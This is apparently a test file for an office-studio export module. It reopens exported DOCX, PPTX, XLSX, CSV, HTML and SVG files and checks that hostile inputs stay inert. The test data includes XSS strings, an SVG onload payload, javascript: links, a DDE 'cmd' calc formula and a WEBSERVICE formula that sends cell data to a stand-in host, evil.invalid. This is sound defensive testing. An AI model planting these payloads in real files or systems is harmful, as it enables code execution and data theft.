import {mkdir,writeFile} from 'node:fs/promises';
import {join} from 'node:path';
import {crc32,deflateSync} from 'node:zlib';
import {describe,expect,it} from 'vitest';
import {StudioSpreadsheet,type StudioSlides} from '@agent-os/contracts/studio';
import {neutralText,plainText} from '../../apps/web/src/studio-csv.ts';
import {importMarkdown,writeDocument} from '../../apps/web/src/studio-document.ts';
import {exportFile,type ExportFormat} from '../../apps/web/src/studio-export.ts';
import {slidesPptx} from '../../apps/web/src/studio-export-pptx.ts';
import {importXlsx} from '../../apps/web/src/studio-import.ts';
import {readXml} from '../../apps/web/src/studio-xml.ts';
import {openZip} from '../../apps/web/src/studio-zip.ts';
import {studioContents} from './studio-ui-fixtures.ts';

/*
 * Exported files opened again and checked part by part, with hostile texts (docs/artifacts.md, step 4). STUDIO_FILES_DIR=<folder> also keeps
 * the files, to open them with other programs.
 */
type Kind='document'|'slides'|'spreadsheet'|'data'|'whiteboard';
const sourceOf=(kind:Kind)=>Object.values(studioContents[kind].files)[0]!;
const keep=async(name:string,bytes:Uint8Array)=>{const dir=process.env.STUDIO_FILES_DIR;if(dir){await mkdir(dir,{recursive:true});await writeFile(join(dir,name),bytes);}};
async function made(kind:Kind,content:unknown,format:ExportFormat,label:string=kind){
 const file=await exportFile(kind,typeof content==='string'?content:JSON.stringify(content),studioContents[kind].title,format),bytes=new Uint8Array(await file.blob.arrayBuffer());
 await keep(label+'.'+file.name.split('.').at(-1)!,bytes);
 return {...file,bytes,text:new TextDecoder().decode(bytes)};
}
const hostile='<script>alert(1)</script><img src=x onerror=alert(1)> & "\' ]]> \u0008 {{x}} <!ENTITY a "b">';
/** A real 2×1 PNG. */
const png=(()=>{
 const chunk=(type:string,data:Uint8Array)=>{const body=Buffer.concat([Buffer.from(type),data]),size=Buffer.alloc(4),sum=Buffer.alloc(4);size.writeUInt32BE(data.length);sum.writeUInt32BE(crc32(body));return Buffer.concat([size,body,sum]);};
 return Buffer.concat([Buffer.from([0x89,0x50,0x4e,0x47,13,10,26,10]),chunk('IHDR',Buffer.from([0,0,0,2,0,0,0,1,8,2,0,0,0])),chunk('IDAT',deflateSync(Buffer.from([0,255,0,0,0,0,255]))),chunk('IEND',Buffer.alloc(0))]).toString('base64');
})();

/** Every part of an Office file is well-formed XML for our strict reader, listed in the content types, and points at nothing outside. */
async function inspect(bytes:Uint8Array){
 const zip=openZip(bytes),parts=new Map<string,string>(),decoder=new TextDecoder('utf-8',{fatal:true});
 for(const name of zip.names){const data=await zip.read(name);if(/\.(?:xml|rels)$/.test(name))parts.set(name,decoder.decode(data));}
 const defaults=new Set<string>(),overrides=new Set<string>();
 readXml(parts.get('[Content_Types].xml')!,{open(name,attributes){if(name==='Default')defaults.add(attributes.Extension!);if(name==='Override')overrides.add(attributes.PartName!.slice(1));}});
 for(const name of zip.names)expect(defaults.has(name.split('.').at(-1)!)||overrides.has(name),name).toBe(true);
 for(const name of overrides)expect(zip.has(name),name).toBe(true);
 for(const [name,xml] of parts){
  readXml(xml,{});
  if(!name.endsWith('.rels'))continue;
  const folder=name.slice(0,name.lastIndexOf('_rels/')).split('/').filter(Boolean),ids=new Set<string>();
  readXml(xml,{open(tag,attributes){
   if(tag!=='Relationship')return;
   expect(attributes.TargetMode,name).toBeUndefined();expect(attributes.Target).not.toMatch(/^[a-z]+:|^\/\//i);expect(ids.has(attributes.Id!)).toBe(false);ids.add(attributes.Id!);
   const path=[...folder];for(const part of attributes.Target!.split('/'))if(part==='..')path.pop();else path.push(part);
   expect(zip.has(path.join('/')),name+' → '+path.join('/')).toBe(true);
  }});
 }
 expect(zip.names.filter(name=>/vba|macro|activeX|oleObject|externalLink/i.test(name))).toEqual([]);
 const texts=(name:string)=>{let out='',inside=false;readXml(parts.get(name)!,{open(tag){inside=tag==='t';},text(text){if(inside)out+=text;},close(tag){if(tag==='t')inside=false;if(tag==='p')out+='\n';}});return out;};
 return {zip,parts,texts};
}

describe('Office files',()=>{
 it('a document as DOCX: headings, lists, tables and code, every text escaped, links as plain text',async()=>{
  const {bytes}=await made('document',sourceOf('document'),'docx'),{parts,texts}=await inspect(bytes),xml=parts.get('word/document.xml')!;
  expect(texts('word/document.xml')).toContain('배포 절차');expect(xml).toContain('<w:pStyle w:val="Heading1"/>');
  expect(xml.match(/<w:tbl>/g)).toHaveLength(1);expect(xml.match(/<w:tr>/g)).toHaveLength(3);
  expect(xml).toContain('<w:numId w:val="2"/>');expect(xml).toContain('<w:numId w:val="1"/>');expect(xml).toContain('<w:rPr><w:b/></w:rPr>');
  const bad=await inspect((await made('document',{blocks:[{type:'markdown',text:'# '+hostile+'\n\n[클릭](https://example.com/a?b=1&c=2) *기울임*\n\n'+hostile}]},'docx','document-hostile')).bytes),text=bad.texts('word/document.xml');
  expect(text).toContain('<script>alert(1)</script>');expect(text).toContain('클릭 (https://example.com/a?b=1&c=2)');
  expect(bad.parts.get('word/document.xml')).not.toMatch(/<script|w:hyperlink|w:fldSimple|w:instrText|w:object/);
  expect(bad.parts.get('word/document.xml')).toContain('<w:i/>');
 });
 it('slides as PPTX: texts, shapes, a real chart with its sheet, notes and pictures',async()=>{
  const {bytes}=await made('slides',sourceOf('slides'),'pptx'),{zip,parts,texts}=await inspect(bytes);
  expect(zip.names.filter(name=>/^ppt\/slides\/slide\d+\.xml$/.test(name))).toHaveLength(3);
  expect(texts('ppt/slides/slide1.xml')).toContain('신제품이 푸는 문제');expect(texts('ppt/notesSlides/notesSlide1.xml')).toContain('숫자는 설문 결과입니다.');
  expect(parts.get('ppt/slides/slide1.xml')).toContain('<a:tailEnd type="triangle"/>');expect(parts.get('ppt/slides/slide2.xml')).toContain('<a:srgbClr val="16324F"/>');
  expect(parts.get('ppt/charts/chart1.xml')).toContain('<c:barChart>');expect(parts.get('ppt/charts/chart1.xml')).toContain('주당 반복 작업 시간');
  const sheet=await importXlsx(await zip.read('ppt/embeddings/sheet1.xlsx'));
  expect(sheet.book.sheets[0]!.cells).toMatchObject({B1:{value:'지금'},A2:{value:'영업'},C4:{value:3}});
 });
 it('hostile slides: every kind of chart, odd pictures and texts stay data',async()=>{
  const deck:StudioSlides={aspect:'4:3',slides:[{layout:'blank',notes:hostile,elements:[
   {type:'markdown',x:0,y:0,w:50,h:20,text:hostile+'\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n1. 하나'},{type:'shape',x:0,y:30,w:20,h:20,shape:'ellipse',text:hostile,fill:'#11223344'},{type:'image',x:50,y:0,w:50,h:50,src:'data:image/png;base64,'+png,alt:hostile},
   {type:'image',x:50,y:50,w:50,h:50,src:'data:image/svg+xml;base64,'+btoa('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>'),alt:'벡터'},
   ...(['bar','line','area','pie','scatter'] as const).map((type,index)=>({type:'chart' as const,x:index*20,y:60,w:20,h:40,chart:{type,title:hostile,categories:['=1+1','2'],series:[{name:'=cmd|x',values:[1,null]},{name:'b',values:[3,4]}]}}))]}]};
  const result=await slidesPptx(deck,hostile,async()=>null),bad=await inspect(result.bytes);await keep('slides-hostile.pptx',result.bytes);
  expect(result.notes).toEqual(['바꿀 수 없는 그림은 대체 글로 넣었습니다.']);
  expect(bad.zip.names.filter(name=>name.startsWith('ppt/media/'))).toEqual(['ppt/media/image1.png']);
  // The 2×1 picture keeps its shape inside its box.
  expect(bad.parts.get('ppt/slides/slide1.xml')).toContain('<a:off x="4572000" y="571500"/><a:ext cx="4572000" cy="2286000"/>');
  expect(bad.texts('ppt/slides/slide1.xml')).toContain('[그림: 벡터]');
  for(const [name,xml] of bad.parts)expect(xml,name).not.toMatch(/<script|hlinkClick|p:oleObj|p:custData|onload/);
  expect(bad.parts.get('ppt/charts/chart5.xml')).toContain('<c:scatterChart>');
 });
 it('a spreadsheet as XLSX and back: values, formats, live formulas we know and only values for the rest',async()=>{
  const {bytes}=await made('spreadsheet',sourceOf('spreadsheet'),'xlsx'),{parts}=await inspect(bytes),{book}=await importXlsx(bytes),xml=parts.get('xl/worksheets/sheet1.xml')!;
  expect(xml).toContain('<f>SUM(B2:B3)</f><v>9600000</v>');expect(xml).not.toContain('WEBSERVICE');
  expect(book.sheets.map(sheet=>sheet.name)).toEqual(['예산','메모']);
  expect(book.sheets[0]!.cells).toMatchObject({A1:{value:'항목',format:{bold:true}},B4:{formula:'=SUM(B2:B3)',value:9600000,format:{number:'#,##0',bold:true}},A4:{format:{fill:'#e6eef8'}},B5:{format:{number:'0.0%'}},B6:{value:'저장된 값'}});
  expect(book.sheets[0]!.cells.B6!.formula).toBeUndefined();expect(book.sheets[0]!.columnWidths!.A).toBe(140);
 });
 it('formula injection: texts stay texts, foreign functions never get into a file, odd sheet names are made safe',async()=>{
  const texts=['=1+1','+1',"-1+cmd|'/c calc'!A0",'@SUM(1)','\t=1','\uff1d1','보통 글'],long='긴 이름: [1]/시트*?입니다 아주아주아주아주 길어요',cells:Record<string,unknown>=Object.fromEntries(texts.map((value,index)=>['A'+(index+1),{value}]));
  Object.assign(cells,{B1:{value:-5},B2:{formula:'=IF(FALSE,1/0+WEBSERVICE("http://evil.invalid/?"&A1),2)',value:2},B3:{formula:"=cmd|'/c calc'!A0"},B4:{formula:'=HYPERLINK("http://evil.invalid","x")',value:'=evil'},B5:{formula:'=1/0'},B6:{formula:'=concat(A7,"concat(1)")'},B7:{formula:'=B7'},B8:{formula:"='"+long+"'!A1+1"}});
  const content={sheets:[{name:'S',cells},{name:long,cells:{A1:{value:1}}},{name:long.replace('/','_')+'!',cells:{}}]};
  expect(StudioSpreadsheet.safeParse(content).success).toBe(true);
  const {bytes}=await made('spreadsheet',content,'xlsx','spreadsheet-hostile'),{parts}=await inspect(bytes),xml=parts.get('xl/worksheets/sheet1.xml')!;
  const formulas=[...xml.matchAll(/<f>(.*?)<\/f>/g)].map(match=>match[1]!);
  expect(formulas).toEqual(['1/0','_xlfn.CONCAT(A7,&quot;concat(1)&quot;)',expect.stringMatching(/^&#39;긴 이름_ _1__시트.*&#39;!A1\+1$/)]);
  expect(xml).not.toMatch(/<f[^>]*>[^<]*(?:WEBSERVICE|HYPERLINK|cmd)/);
  for(let row=1;row<=6;row++)expect(xml).toMatch(new RegExp('<c r="A'+row+'" s="\\d+" t="inlineStr">'));
  expect(xml).toContain('<c r="A7" t="inlineStr">');expect(parts.get('xl/styles.xml')).toContain('quotePrefix="1"');
  const names=[...parts.get('xl/workbook.xml')!.matchAll(/<sheet name="([^"]*)"/g)].map(match=>match[1]!);
  expect(new Set(names.map(name=>name.toLowerCase())).size).toBe(3);for(const name of names)expect(name).toMatch(/^[^\[\]:*?/\\]{1,31}$/);
  const {book}=await importXlsx(bytes);
  expect(texts.map((_,index)=>book.sheets[0]!.cells['A'+(index+1)]!.value)).toEqual(texts);
  expect(book.sheets[0]!.cells.A1!.formula).toBeUndefined();expect(book.sheets[0]!.cells.B6!.formula).toBe('=CONCAT(A7,"concat(1)")');
 });
});

describe('text and picture files',()=>{
 it('CSV: neutralised texts, untouched numbers, a mark for Korean, a ZIP for several sheets',async()=>{
  for(const text of ['=1','+1','-x','@a',' =1','\t1','\r1','\uff1d1','\uff20a'])expect(neutralText(text),JSON.stringify(text)).toBe("'"+text);
  for(const text of ['a=1','1-2','','가'])expect(neutralText(text)).toBe(text);
  expect(plainText("'=1")).toBe('=1');expect(plainText("'a")).toBe("'a");
  const data=await made('data',{columns:[{key:'a',label:'=머리',type:'text'},{key:'b',type:'number'}],rows:[['=HYPERLINK("http://x")',-5],['쉼표, "따옴표"\n줄',null]]},'csv');
  expect(data.text).toBe("'=머리,b\r\n\"'=HYPERLINK(\"\"http://x\"\")\",-5\r\n\"쉼표, \"\"따옴표\"\"\n줄\",\r\n");
  expect([...data.bytes.slice(0,3)]).toEqual([0xef,0xbb,0xbf]);
  const book=await made('spreadsheet',sourceOf('spreadsheet'),'csv'),zip=openZip(book.bytes);
  expect(book.name).toBe('월별 예산 csv.zip');expect(zip.names).toEqual(['예산.csv','메모.csv']);
  expect(new TextDecoder().decode(await zip.read('예산.csv'))).toContain('합계,9600000,9765000,초과');
 });
 it('HTML: one file without script that may load nothing; hostile Markdown is text',async()=>{
  const {text}=await made('document',{blocks:[{type:'markdown',text:hostile+'\n\n[x](javascript:alert(1)) [y](https://a.b/"onclick=1)\n\n```html\n</code><script>1</script>\n```'}]},'html','document-hostile');
  const tags=[...text.matchAll(/<\/?([a-z][a-z0-9]*)/gi)].map(match=>match[1]!.toLowerCase()),allowed=new Set(['html','head','meta','title','style','body','p','a','pre','code']);
  expect(tags.filter(tag=>!allowed.has(tag))).toEqual([]);
  expect(text).toContain('default-src &#39;none&#39;');
  expect([...text.matchAll(/href="([^"]*)"/g)].map(match=>match[1])).toEqual(['https://a.b/&quot;onclick=1']);
  const normal=await made('document',sourceOf('document'),'html');expect(normal.text).toMatch(/<h1>배포 절차<\/h1>[\s\S]*<ol><li>[\s\S]*<table>/);
 });
 it('Markdown is the document itself and comes back the same',async()=>{
  const {text}=await made('document',sourceOf('document'),'md'),twice=await made('document',writeDocument(importMarkdown(text)),'md','document-twice');
  expect(twice.text).toBe(text);
 });
 it('SVG of charts and boards: only shapes and texts on white, references inside the file only',async()=>{
  const charts=await made('data',sourceOf('data'),'svg'),zip=openZip(charts.bytes);
  expect(zip.names).toEqual(['1 월별 추이.svg','2 부산 월별 비중.svg']);
  for(const name of zip.names){const bytes=await zip.read(name);await keep(name,bytes);readXml(new TextDecoder().decode(bytes),{open(tag){expect(['svg','rect','g','path','line','polyline','polygon','text','tspan','circle']).toContain(tag);}});}
  const board=await made('whiteboard',{elements:[{type:'shape',id:'a',x:0,y:0,w:120,h:60,shape:'diamond',text:hostile},{type:'note',id:'n',x:200,y:0,w:80,h:90,text:'아주 긴 메모가 여러 줄로 나뉘어 들어갑니다'},{type:'text',id:'t',x:0,y:100,text:hostile},{type:'draw',id:'d',points:[0,0,10,10,20,0],color:'#ff0000'},{type:'arrow',id:'r',from:{id:'a'},to:{x:9,y:200},label:hostile}]},'svg','whiteboard-hostile');
  const seen:string[]=[];
  readXml(board.text,{open(tag,attributes){seen.push(tag);for(const [key,value] of Object.entries(attributes)){expect(key).not.toMatch(/^on|href|style/i);if(/url\(/.test(value))expect(value).toBe('url(#arrow)');}}});
  expect(seen.filter(tag=>/script|foreignObject|image|use|style|^a$/i.test(tag))).toEqual([]);
  expect(seen.filter(tag=>tag==='tspan').length).toBeGreaterThan(4);expect(board.text).toContain('fill="#ffffff"');
  await made('whiteboard',sourceOf('whiteboard'),'svg');
 });
 it('refuses a version that is not what its kind says, and formats a kind does not have',async()=>{
  await expect(exportFile('whiteboard','{"elements":[{"type":"evil"}]}','x','svg')).rejects.toThrow();
  await expect(exportFile('document',sourceOf('document'),'x','xlsx')).rejects.toThrow(/형식/);
 });
});
